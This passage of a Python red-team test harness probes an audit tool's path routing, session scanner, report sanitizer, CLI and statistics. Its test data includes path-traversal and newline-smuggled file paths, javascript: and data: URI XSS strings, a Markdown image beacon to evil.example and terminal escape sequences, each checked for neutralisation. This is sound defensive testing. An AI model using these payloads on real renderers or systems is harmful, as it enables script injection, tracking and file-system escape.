            '{"a":' * 500 + "1" + "}" * 500, encoding="utf-8"
        )
        try:
            res_deep = meta_audit.scan_research_sessions(root)
            deep_ok = any("s_deep" in w and "depth" in w.lower() for w in res_deep["warnings"])
            deep_detail = f"warnings={res_deep['warnings']}"
        except Exception as exc:  # pragma: no cover
            deep_ok = False
            deep_detail = f"raised {type(exc).__name__}: {exc}"
        add_adv(
            "g3_scan_deep_dict_500", deep_ok,
            "RC2-28", "session_scanner_depth_unbounded", "HIGH", deep_detail,
        )

    with tempfile.TemporaryDirectory(prefix="rt2-scan-sym-") as td:
        root = Path(td)
        outside = root / "outside_hyp.json"
        outside.write_text('{"hypotheses":[{"status":"ACCEPTED"}]}', encoding="utf-8")

        # 2. Symlinked hypotheses.json pointing outside session dir
        s_sym = root / "s_sym"
        (s_sym / "state").mkdir(parents=True)
        os.symlink(outside, s_sym / "state" / "hypotheses.json")
        res_sym = meta_audit.scan_research_sessions(root)
        sym_ok = (
            res_sym["hypothesis_totals"]["ACCEPTED"] == 0
            and any("s_sym" in w and "unreadable" in w for w in res_sym["warnings"])
        )
        add_adv(
            "g3_scan_symlink_hypotheses", sym_ok,
            "RC2-29", "session_scanner_symlink_follow", "HIGH",
            f"totals={res_sym['hypothesis_totals']} warnings={res_sym['warnings']}",
        )

    with tempfile.TemporaryDirectory(prefix="rt2-scan-rtsym-") as td:
        root = Path(td)
        outside = root / "outside_rt.json"
        outside.write_text('{"internal_score": 0.99, "redteam_score": 0.50}', encoding="utf-8")

        # 3. Symlinked redteam/*.json pointing outside session dir
        s_rt = root / "s_rt"
        (s_rt / "redteam").mkdir(parents=True)
        os.symlink(outside, s_rt / "redteam" / "scores.json")
        res_rt = meta_audit.scan_research_sessions(root)
        rt_ok = (
            res_rt["anti_goodhart_divergence"] is None
            and any("scores.json" in w for w in res_rt["warnings"])
        )
        add_adv(
            "g3_scan_symlink_redteam_json_warned", rt_ok,
            "RC2-30", "session_scanner_silent_symlink_skip", "LOW",
            f"agdi={res_rt['anti_goodhart_divergence']} warnings={res_rt['warnings']}",
        )

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "G3",
        "title": "D12 Meta-Audit MinHash & Session Scanner (Generalization)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# G4: CIRS Selective Routing & Path Escapes (Generalization)
# ---------------------------------------------------------------------------
def run_g4(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(
        pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "G4", detail)

    cases: list[tuple[str, list[str], int, str, str, str]] = [
        (
            "g4_mixed_sep_escape",
            ["HearthAV\\src\\..\\..\\etc\\passwd"],
            3, "RC2-31", "cirs_mixed_sep_escape", "HIGH",
        ),
        (
            "g4_embedded_newline_bpf_smuggle",
            ["HearthAV/docs/a.md\nHearthAV/core/bpf/sensor.bpf.c"],
            3, "RC2-32", "cirs_newline_path_smuggling", "CRITICAL",
        ),
        (
            "g4_embedded_cr_bpf_smuggle",
            ["HearthAV/docs/a.md\rHearthAV/core/bpf/sensor.bpf.c"],
            3, "RC2-33", "cirs_newline_path_smuggling", "CRITICAL",
        ),
        (
            "g4_dot_segment_guard",
            ["HearthAV/src/audit_policy/./guard.py"],
            3, "RC2-34", "cirs_dot_segment_bypass", "HIGH",
        ),
        (
            "g4_audit_lab_probes_detection",
            ["HearthAV/tools/audit_lab/probes_detection.py"],
            3, "RC2-35", "cirs_auditor_code_not_tier3", "MEDIUM",
        ),
        (
            "g4_hearth_ipc_lib_rs",
            ["HearthAV/core/crates/hearth-ipc/src/lib.rs"],
            3, "RC2-36", "cirs_ipc_crate_below_tier3", "MEDIUM",
        ),
        (
            "g4_mixed_doc_and_hearthaudit",
            ["HearthAV/docs/a.md", "HearthAV/tools/hearthaudit.py"],
            3, "RC2-37", "cirs_auditor_code_not_tier3", "HIGH",
        ),
        (
            "g4_dotdot_inside_hearth_to_bpf",
            ["HearthAV/src/../core/bpf/sensor.bpf.c"],
            3, "RC2-38", "cirs_dotdot_collapse_bypass", "HIGH",
        ),
    ]
    for pid, flist, min_tier, fid, fclass, sev in cases:
        res = runner.select_domains_for_diff(flist, REPO_ROOT)
        caught = int(res["tier"]) >= min_tier
        add_adv(
            pid, caught, fid, fclass, sev,
            f"files={flist!r} -> tier={res['tier']} domains={res['selected_domains']} reasons={res['reasons']}",
        )

    # Trailing newline in path: docs/a.md\n should normalize cleanly to Tier 0 (benign)
    res_tnl = runner.select_domains_for_diff(["HearthAV/docs/a.md\n"], REPO_ROOT)
    benign.append({
        "id": "g4_b01_trailing_newline_doc",
        "false_positive": int(res_tnl["tier"]) != 0,
        "tier": res_tnl["tier"],
    })

    # Clean doc control
    res_doc = runner.select_domains_for_diff(["HearthAV/docs/README.md"], REPO_ROOT)
    benign.append({
        "id": "g4_b02_clean_doc",
        "false_positive": int(res_doc["tier"]) != 0,
        "tier": res_doc["tier"],
    })

    # Direct cirs_router symlink-outside-repo check
    with tempfile.TemporaryDirectory(prefix="rt2-cirs-") as td:
        fake_root = Path(td) / "repo"
        (fake_root / "HearthAV" / "docs").mkdir(parents=True)
        outside = Path(td) / "outside_secret"
        outside.write_text("x", encoding="utf-8")
        sym = fake_root / "HearthAV" / "docs" / "link.md"
        os.symlink(outside, sym)
        norm = cirs_router.normalize_repo_path(str(sym), fake_root)
        res_sym = runner.select_domains_for_diff([str(sym)], fake_root)
        caught_sym = norm.startswith("__FAIL_CLOSED__:") and int(res_sym["tier"]) == 3
        add_adv(
            "g4_abs_symlink_escape_repo", caught_sym,
            "RC2-39", "cirs_symlink_escape_outside_repo", "HIGH",
            f"norm={norm!r} tier={res_sym['tier']}",
        )

    # Trailing newline raw path on cirs_router.normalize_repo_path (ensure no control char preserved)
    norm_tnl = cirs_router.normalize_repo_path("HearthAV/docs/a.md\n", REPO_ROOT)
    add_adv(
        "g4_trailing_newline_stripped_no_ctrl", ("\n" not in norm_tnl and "\r" not in norm_tnl),
        "RC2-40", "cirs_ctrl_char_in_normalized_path", "LOW",
        f"norm={norm_tnl!r}",
    )

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "G4",
        "title": "CIRS Selective Routing & Path Escapes (Generalization)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# G5: elder-report & Markdown/ANSI Sanitization (Generalization)
# ---------------------------------------------------------------------------
def _render_with_note(catalog: dict[str, Any], note: str) -> str:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    e = _valid_entry("AM-57", cat_map, value=0.0, ci_low=0.0, ci_high=0.0)
    e["evidence_note"] = note
    b = _wrap_bundle("rt2-elder-test", [e])
    b.update({"tier": "S1", "automated_scope_verdict": "VERIFIED", "global_72_verdict": "EPISTEMICALLY_INCONCLUSIVE", "measured_count": 1, "total_metrics": 72})
    return runner.render_elder_report(b)


def run_g5(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    benign: list[dict[str, Any]] = []

    def add_adv(
        pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "G5", detail)

    # 1. Reference-style Markdown link
    md_ref = _render_with_note(catalog, "[safe][1]\n[1]: javascript:alert(1)")
    ref_safe = ("javascript:" not in md_ref.lower()) and ("[safe][1]" not in md_ref)
    add_adv(
        "g5_ref_style_md_link", ref_safe,
        "RC2-41", "elder_report_markdown_link_injection", "HIGH",
        f"rendered_snippet={md_ref.splitlines()[10]!r}",
    )

    # 2. HTML entity-encoded javascript:
    md_ent = _render_with_note(catalog, "&#106;avascript:alert(1)")
    ent_safe = ("&#106;avascript:" not in md_ent) and ("&amp;#106;avascript:" in md_ent)
    add_adv(
        "g5_html_entity_javascript", ent_safe,
        "RC2-42", "elder_report_entity_uri_injection", "HIGH",
        f"rendered_snippet={md_ent.splitlines()[10]!r}",
    )

    # 3. Unicode tag characters U+E0001..U+E007F
    tag_payload = "OK" + "".join(chr(cp) for cp in (0xE0001, 0xE0041, 0xE0042, 0xE007F))
    md_tag = _render_with_note(catalog, tag_payload)
    tag_safe = not any(0xE0000 <= ord(ch) <= 0xE007F for ch in md_tag)
    add_adv(
        "g5_unicode_tag_chars", tag_safe,
        "RC2-43", "elder_report_unicode_tag_leak", "MEDIUM",
        f"tag_chars_remaining={sum(1 for c in md_tag if 0xE0000 <= ord(c) <= 0xE007F)}",
    )

    # 4. C1 0x9D OSC unterminated 8 KiB bomb
    c1_bomb = "\x9d8;;https://evil.example/" + ("x" * 8192)
    md_c1 = _render_with_note(catalog, c1_bomb)
    c1_safe = ("evil.example" not in md_c1) and ("\x9d" not in md_c1) and (len(md_c1) < 4096)
    has_9d = "\x9d" in md_c1
    add_adv(
        "g5_c1_osc_unterminated_8k", c1_safe,
        "RC2-44", "elder_report_c1_osc_bypass", "MEDIUM",
        f"has_evil={'evil.example' in md_c1} has_9d={has_9d} total_len={len(md_c1)}",
    )

    # 5. data:text/html,<script>alert(1)</script>
    md_data = _render_with_note(catalog, "data:text/html,<script>alert(1)</script>")
    data_safe = ("data:" not in md_data.lower()) and ("<script>" not in md_data.lower())
    add_adv(
        "g5_data_uri_script", data_safe,
        "RC2-45", "elder_report_data_uri_injection", "HIGH",
        f"rendered_snippet={md_data.splitlines()[10]!r}",
    )

    # 6. Markdown image exfiltration
    md_img = _render_with_note(catalog, "![badge](https://evil.example/track.png)")
    img_safe = ("![badge]" not in md_img) and ("](https://" not in md_img)
    add_adv(
        "g5_image_exfil", img_safe,
        "RC2-46", "elder_report_markdown_image_exfil", "HIGH",
        f"rendered_snippet={md_img.splitlines()[10]!r}",
    )

    # 7. Zero-width split javascript: URI
    md_zw = _render_with_note(catalog, "java\u200bscript:alert(1)")
    zw_safe = ("javascript:" not in md_zw.lower()) and ("\u200b" not in md_zw)
    add_adv(
        "g5_zw_split_javascript_uri", zw_safe,
        "RC2-47", "elder_report_zw_uri_bypass", "HIGH",
        f"rendered_snippet={md_zw.splitlines()[10]!r}",
    )

    # 8. Unterminated CSI C1 0x9B bomb
    csi_bomb = "\x9b31;1m" + "ALERT"
    md_csi = _render_with_note(catalog, csi_bomb)
    csi_safe = ("\x9b" not in md_csi) and ("31;1m" not in md_csi)
    add_adv(
        "g5_c1_csi_escape_stripped", csi_safe,
        "RC2-48", "elder_report_c1_csi_bypass", "MEDIUM",
        f"rendered_snippet={md_csi.splitlines()[10]!r}",
    )

    # Benign controls
    md_ok1 = _render_with_note(catalog, "All 12 checks passed with 0 issues.")
    benign.append({"id": "g5_b01_plain_note", "false_positive": "All 12 checks passed with 0 issues." not in md_ok1})
    md_ok2 = _render_with_note(catalog, "Measured latency p99 = 14.2 ms.")
    benign.append({"id": "g5_b02_numeric_note", "false_positive": "Measured latency p99 = 14.2 ms." not in md_ok2})

    caught = sum(1 for c in adv if c["caught"])
    fps = sum(1 for b in benign if b["false_positive"])
    return {
        "surface": "G5",
        "title": "elder-report & Markdown/ANSI Sanitization (Generalization)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": fps,
        "benign_total": len(benign),
        "benign_ci95": _cp95_two(fps, len(benign)),
        "adv_cases": adv,
        "benign_cases": benign,
    }


# ---------------------------------------------------------------------------
# G6: CLI Contract & Edge Cases (hearthaudit.py)
# ---------------------------------------------------------------------------
def _run_cli(args: list[str], timeout_s: int = 30) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, "-I", str(CLI_PATH), *args],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=timeout_s,
        check=False,
    )


def run_g6(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []

    def add_adv(
        pid: str, caught: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": caught, "detail": detail})
        if not caught:
            _record_finding(findings, fid, fclass, sev, "G6", detail)

    with tempfile.TemporaryDirectory(prefix="rt2-cli-") as td:
        missing = Path(td) / "does_not_exist.jsonl"
        empty = Path(td) / "empty.jsonl"
        empty.write_bytes(b"")

        # 1. ledger verify on missing file -> exit 1
        p1 = _run_cli(["ledger", "verify", "--path", str(missing)])
        add_adv(
            "g6_ledger_verify_missing", p1.returncode == 1,
            "RC2-49", "cli_ledger_verify_bad_exit", "MEDIUM",
            f"rc={p1.returncode} stdout={p1.stdout.strip()!r} stderr={p1.stderr.strip()!r}",
        )

        # 2. ledger verify on empty 0-byte file -> exit 1
        p2 = _run_cli(["ledger", "verify", "--path", str(empty)])
        add_adv(
            "g6_ledger_verify_empty", p2.returncode == 1,
            "RC2-50", "cli_ledger_verify_bad_exit", "MEDIUM",
            f"rc={p2.returncode} stdout={p2.stdout.strip()!r} stderr={p2.stderr.strip()!r}",
        )

    # 3. run --tier S0 --diff -v -> exit 1 (NOT 2!)
    p3 = _run_cli(["run", "--tier", "S0", "--diff", "-v"])
    add_adv(
        "g6_run_diff_dash_v", p3.returncode == 1,
        "RC2-51", "cli_diff_flag_exit_code", "LOW",
        f"rc={p3.returncode} stderr={p3.stderr.strip()!r}",
    )

    # 4. run --tier S0 --diff=-v -> exit 1 (NOT 2!)
    p4 = _run_cli(["run", "--tier", "S0", "--diff=-v"])
    add_adv(
        "g6_run_diff_equals_dash_v", p4.returncode == 1,
        "RC2-52", "cli_diff_flag_exit_code", "LOW",
        f"rc={p4.returncode} stderr={p4.stderr.strip()!r}",
    )

    # 5. run --tier S0 --diff HEAD --diff -v -> second --diff bypasses _check_diff_flag_arg break
    p5 = _run_cli(["run", "--tier", "S0", "--diff", "HEAD", "--diff", "-v"])
    add_adv(
        "g6_run_diff_second_dash_v", p5.returncode == 1,
        "RC2-53", "cli_diff_flag_exit_code", "LOW",
        f"rc={p5.returncode} stderr={p5.stderr.strip()!r}",
    )

    # 6. run --tier S0 --domains D99 -> must fail closed (exit 1), NOT silently accept unknown domain
    p6 = _run_cli(["run", "--tier", "S0", "--domains", "D99", "--json"])
    add_adv(
        "g6_run_domains_d99", p6.returncode == 1,
        "RC2-54", "cli_unknown_domain_accepted", "MEDIUM",
        f"rc={p6.returncode} stdout_head={p6.stdout[:160].strip()!r} stderr={p6.stderr.strip()!r}",
    )

    caught = sum(1 for c in adv if c["caught"])
    return {
        "surface": "G6",
        "title": "CLI Contract & Edge Cases (hearthaudit.py)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": 0,
        "benign_total": 0,
        "benign_ci95": [0.0, 1.0],
        "adv_cases": adv,
        "benign_cases": [],
    }


# ---------------------------------------------------------------------------
# G7: Statistical Robustness (Null Streams, CP alpha=0.01, Skewed Kappa)
# ---------------------------------------------------------------------------
def run_g7(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv: list[dict[str, Any]] = []
    rng = random.Random(20261228)

    def add_adv(
        pid: str, ok: bool, fid: str, fclass: str, sev: str, detail: str
    ) -> None:
        adv.append({"id": pid, "caught": ok, "detail": detail})
        if not ok:
            _record_finding(findings, fid, fclass, sev, "G7", detail)

    n_trials = 2500
    horizon = 40
    mu0 = 0.95
    threshold = 20.0

    # 1 & 2. Constant 0.95 null stream (2,500 trials)
    const_stream = [0.95] * horizon
    b_cross_c = 0
    e_cross_c = 0
    for _ in range(n_trials):
        bm = stats.betting_martingale_eprocess(const_stream, mu0=mu0, alpha=0.05, alternative="less")
        if bm["rejected"]:
            b_cross_c += 1
        ed = stats.sequential_regression_edetector(const_stream, baseline_mu0=mu0, delta_drop=0.05, threshold=threshold)
        if ed["alarm_triggered"]:
            e_cross_c += 1
    b_hi_c = _cp95_upper(b_cross_c, n_trials)
    e_hi_c = _cp95_upper(e_cross_c, n_trials)
    add_adv(
        "g7_betting_null_const_095", b_hi_c <= 0.05,
        "RC2-55", "ville_inequality_violation", "CRITICAL",
        f"crossings={b_cross_c}/{n_trials} cp95_upper={b_hi_c}",
    )
    add_adv(
        "g7_edetector_null_const_095", e_hi_c <= 0.05,
        "RC2-56", "ville_inequality_violation", "CRITICAL",
        f"crossings={e_cross_c}/{n_trials} cp95_upper={e_hi_c}",
    )

    # 3 & 4. Bernoulli(0.99) null stream (2,500 trials)
    b_cross_b = 0
    e_cross_b = 0
    for _ in range(n_trials):
        stream = [1.0 if rng.random() < 0.99 else 0.0 for _ in range(horizon)]
        bm = stats.betting_martingale_eprocess(stream, mu0=mu0, alpha=0.05, alternative="less")
        if bm["rejected"]:
            b_cross_b += 1
        ed = stats.sequential_regression_edetector(stream, baseline_mu0=mu0, delta_drop=0.05, threshold=threshold)
        if ed["alarm_triggered"]:
            e_cross_b += 1
    b_hi_b = _cp95_upper(b_cross_b, n_trials)
    e_hi_b = _cp95_upper(e_cross_b, n_trials)
    add_adv(
        "g7_betting_null_bern_099", b_hi_b <= 0.05,
        "RC2-57", "ville_inequality_violation", "CRITICAL",
        f"crossings={b_cross_b}/{n_trials} cp95_upper={b_hi_b}",
    )
    add_adv(
        "g7_edetector_null_bern_099", e_hi_b <= 0.05,
        "RC2-58", "ville_inequality_violation", "CRITICAL",
        f"crossings={e_cross_b}/{n_trials} cp95_upper={e_hi_b}",
    )

    # 5. Clopper-Pearson alpha=0.01 boundary checks
    lo0, hi0 = stats.clopper_pearson_ci(0, 100, alpha=0.01)
    expected_hi0 = 1.0 - (0.005 ** (1.0 / 100.0))
    lon, hin = stats.clopper_pearson_ci(100, 100, alpha=0.01)
    expected_lon = 0.005 ** (1.0 / 100.0)
    lo1, hi1 = stats.clopper_pearson_ci(1, 100, alpha=0.01)
    lo99, hi99 = stats.clopper_pearson_ci(99, 100, alpha=0.01)
    _, hi_big = stats.clopper_pearson_ci(0, 100000, alpha=0.01)
    expected_hi_big = 1.0 - (0.005 ** (1.0 / 100000.0))
    cp_ok = (
        lo0 == 0.0 and abs(hi0 - expected_hi0) < 1e-12
        and hin == 1.0 and abs(lon - expected_lon) < 1e-12
        and 0.0 < lo1 < hi1 < 1.0
        and abs(lo1 - (1.0 - hi99)) < 1e-10
        and abs(hi1 - (1.0 - lo99)) < 1e-10
        and abs(hi_big - expected_hi_big) < 1e-12
    )
    add_adv(
        "g7_clopper_pearson_alpha_001", cp_ok,
        "RC2-59", "clopper_pearson_boundary_error", "HIGH",
        f"hi0={hi0:.8f} (exp {expected_hi0:.8f}) lon={lon:.8f} hi_big={hi_big:.8e} (exp {expected_hi_big:.8e})",
    )

    # 6. Cohen's kappa on skewed marginal matrices
    k_skew = stats.cohens_kappa([[90, 5], [5, 0]])
    # p_o = 0.90, p_e = 0.95*0.95 + 0.05*0.05 = 0.905 -> kappa = -0.005 / 0.095 = -1/19
    exp_skew = -1.0 / 19.0
    k_skew2 = stats.cohens_kappa([[98, 1], [1, 0]])
    exp_skew2 = (0.98 - (0.99 * 0.99 + 0.01 * 0.01)) / (1.0 - (0.99 * 0.99 + 0.01 * 0.01))
    k_deg = stats.cohens_kappa([[100, 0], [0, 0]])
    kappa_ok = (
        abs(k_skew - exp_skew) < 1e-12
        and abs(k_skew2 - exp_skew2) < 1e-12
        and k_deg == 1.0
    )
    add_adv(
        "g7_cohens_kappa_skewed", kappa_ok,
        "RC2-60", "cohens_kappa_skew_error", "MEDIUM",
        f"k_90_5_5_0={k_skew:.6f} (exp {exp_skew:.6f}) k_98_1_1_0={k_skew2:.6f} k_deg={k_deg}",
    )

    caught = sum(1 for c in adv if c["caught"])
    return {
        "surface": "G7",
        "title": "Statistical Robustness (Null Streams, CP alpha=0.01, Skewed Kappa)",
        "adv_caught": caught,
        "adv_total": len(adv),
        "adv_ci95": _cp95_two(caught, len(adv)),
        "benign_fp": 0,
        "benign_total": 0,
        "benign_ci95": [0.0, 1.0],
        "adv_cases": adv,
        "benign_cases": [],
        "null_stream_summary": {
            "n_trials_each": n_trials,
            "horizon": horizon,
            "mu0": mu0,
            "delta_drop": 0.05,
            "const_095": {
                "betting_crossings": b_cross_c, "betting_cp95_upper": b_hi_c,
                "edetector_crossings": e_cross_c, "edetector_cp95_upper": e_hi_c,
            },
            "bern_099": {
                "betting_crossings": b_cross_b, "betting_cp95_upper": b_hi_b,
                "edetector_crossings": e_cross_b, "edetector_cp95_upper": e_hi_b,
            },
        },
    }


# ---------------------------------------------------------------------------
# Disjointness Helpers (Dual: vs Dev Corpus AND vs Wargame R1)
# ---------------------------------------------------------------------------
def _extract_dev_texts(corpus: dict[str, Any]) -> list[dict[str, str]]:
    dev: list[dict[str, str]] = []
    suites = corpus.get("suites", {})
    for it in suites.get("minhash_disjointness", {}).get("items", []):
        dev.append({"id": f"{it['id']}_dev", "text": str(it["dev_text"])})
        dev.append({"id": f"{it['id']}_rt", "text": str(it["rt_text"])})
    for it in suites.get("cirs_selective_diffs", {}).get("items", []):
        dev.append({"id": it["id"], "text": json.dumps(it["changed_files"], sort_keys=True)})
    for it in suites.get("elder_and_apt_behavioral", {}).get("items", []):
        dev.append({"id": it["id"], "text": str(it.get("payload", ""))})
    return dev


def _extract_r1_probe_texts() -> list[dict[str, str]]:
    """Dynamically load R1 _LEAK_PAIRS and _MINIMAL_PAIR_TWINS via AST (no exec)."""
    import ast

    tree = ast.parse(R1_SCRIPT_PATH.read_text(encoding="utf-8"))
    out: list[dict[str, str]] = []
    for node in tree.body:
        name = None
        value = None
        if isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
            name = node.target.id
            value = node.value
        elif isinstance(node, ast.Assign) and len(node.targets) == 1 and isinstance(node.targets[0], ast.Name):
            name = node.targets[0].id
            value = node.value
        if name in ("_LEAK_PAIRS", "_MINIMAL_PAIR_TWINS") and value is not None:
            pairs = ast.literal_eval(value)
            for cid, a, b in pairs:
                out.append({"id": f"{cid}_a", "text": str(a)})
                out.append({"id": f"{cid}_b", "text": str(b)})
    return out


def _collect_rt2_probe_texts() -> list[dict[str, str]]:
    rt: list[dict[str, str]] = []
    for cid, src, mut in _R2_LEAK_PAIRS:
        rt.append({"id": f"{cid}_src", "text": src})
        rt.append({"id": f"{cid}_mut", "text": mut})
    for cid, b_txt, a_txt in _R2_MINIMAL_PAIR_TWINS:
        rt.append({"id": f"{cid}_benign", "text": b_txt})
        rt.append({"id": f"{cid}_adv", "text": a_txt})
    return rt


def _trim_disj(d: dict[str, Any]) -> dict[str, Any]:
    return {
        "dev_count": d["dev_count"],
        "rt_count": d["rt_count"],
        "exact_sha256_overlaps": d["exact_sha256_overlaps"],
        "near_duplicate_count": d["near_duplicate_count"],
        "max_jaccard": d["max_jaccard"],
        "minimal_pair_guards_triggered": d["minimal_pair_guards_triggered"],
        "veto_pass": d["veto_pass"],
        "target_pass": d["target_pass"],
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="HearthAudit v1 Red-Team Round 2 Generalization Wargame")
    parser.add_argument("--out", required=True, help="Output JSON report path")
    args = parser.parse_args(argv)

    t0 = time.perf_counter()
    catalog = schema.load_catalog()
    findings: list[dict[str, Any]] = []

    g1 = run_g1(catalog, findings)
    g2 = run_g2(catalog, findings)
    g3 = run_g3(findings)
    g4 = run_g4(findings)
    g5 = run_g5(catalog, findings)
    g6 = run_g6(findings)
    g7 = run_g7(findings)

    surfaces = [g1, g2, g3, g4, g5, g6, g7]
    total_adv_caught = sum(s["adv_caught"] for s in surfaces)
    total_adv = sum(s["adv_total"] for s in surfaces)
    total_benign_fp = sum(s["benign_fp"] for s in surfaces)
    total_benign = sum(s["benign_total"] for s in surfaces)
    rt_catch = total_adv_caught / total_adv if total_adv else 0.0
    rt_benign_fp = total_benign_fp / total_benign if total_benign else 0.0

    # Dual AM-67 Disjointness Proof: vs Dev Corpus AND vs Wargame R1
    corpus = json.loads(CORPUS_PATH.read_text(encoding="utf-8"))
    dev_texts = _extract_dev_texts(corpus)
    r1_texts = _extract_r1_probe_texts()
    rt2_texts = _collect_rt2_probe_texts()

    disj_dev_raw = meta_audit.audit_corpus_disjointness(dev_texts, rt2_texts, jaccard_threshold=0.80, mode="h4_raw")
    disj_dev_struct = meta_audit.audit_corpus_disjointness(dev_texts, rt2_texts, jaccard_threshold=0.80, mode="h4b_structural")
    disj_r1_raw = meta_audit.audit_corpus_disjointness(r1_texts, rt2_texts, jaccard_threshold=0.80, mode="h4_raw")
    disj_r1_struct = meta_audit.audit_corpus_disjointness(r1_texts, rt2_texts, jaccard_threshold=0.80, mode="h4b_structural")

    # Good-Turing / Chao1 (R2 alone AND cumulative R1 + R2)
    r2_class_counts = Counter(f["class"] for f in findings)
    gt_r2 = meta_audit.audit_good_turing_chao1(dict(r2_class_counts))

    r1_findings: list[dict[str, Any]] = []
    if R1_RESULTS_PATH.is_file():
        r1_data = json.loads(R1_RESULTS_PATH.read_text(encoding="utf-8"))
        r1_findings = list(r1_data.get("findings", []))
    cum_class_counts = Counter(f["class"] for f in r1_findings + findings)
    gt_cum = meta_audit.audit_good_turing_chao1(dict(cum_class_counts))

    sev_counts = Counter(f["severity"] for f in findings)
    if sev_counts["CRITICAL"] > 0:
        verdict = "REJECT"
    elif sev_counts["HIGH"] > 0 or rt_benign_fp > 0.0 or rt_catch < 0.95:
        verdict = "REVISE"
    else:
        verdict = "ACCEPT"

    report = {
        "schema_version": 1,
        "audit_round": "R2",
        "generated_at_utc": _dt.datetime.now(_dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "elapsed_s": round(time.perf_counter() - t0, 3),
        "verdict": verdict,
        "totals": {
            "adv_caught": total_adv_caught,
            "adv_total": total_adv,
            "rt_catch": round(rt_catch, 6),
            "rt_catch_ci95": _cp95_two(total_adv_caught, total_adv),
            "benign_fp": total_benign_fp,
            "benign_total": total_benign,
            "rt_benign_fp": round(rt_benign_fp, 6),
            "rt_benign_fp_ci95": _cp95_two(total_benign_fp, total_benign),
        },
        "severity_counts": {k: sev_counts.get(k, 0) for k in ("CRITICAL", "HIGH", "MEDIUM", "LOW")},
        "disjointness_am67": {
            "vs_dev_corpus": {
                "h4_raw": _trim_disj(disj_dev_raw),
                "h4b_structural": _trim_disj(disj_dev_struct),
            },
            "vs_wargame_r1": {
                "h4_raw": _trim_disj(disj_r1_raw),
                "h4b_structural": _trim_disj(disj_r1_struct),
            },
        },
        "good_turing_chao1_r2": gt_r2,
        "good_turing_chao1_cumulative_r1_r2": gt_cum,
        "cumulative_class_counts": dict(sorted(cum_class_counts.items())),
        "findings": findings,
        "surfaces": {s["surface"]: s for s in surfaces},
    }

    out_path = Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    print(
        f"R2 verdict={verdict} adv={total_adv_caught}/{total_adv} ({rt_catch*100:.2f}%) "
        f"benign_fp={total_benign_fp}/{total_benign} ({rt_benign_fp*100:.2f}%) "
        f"findings={len(findings)} elapsed={report['elapsed_s']}s"
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
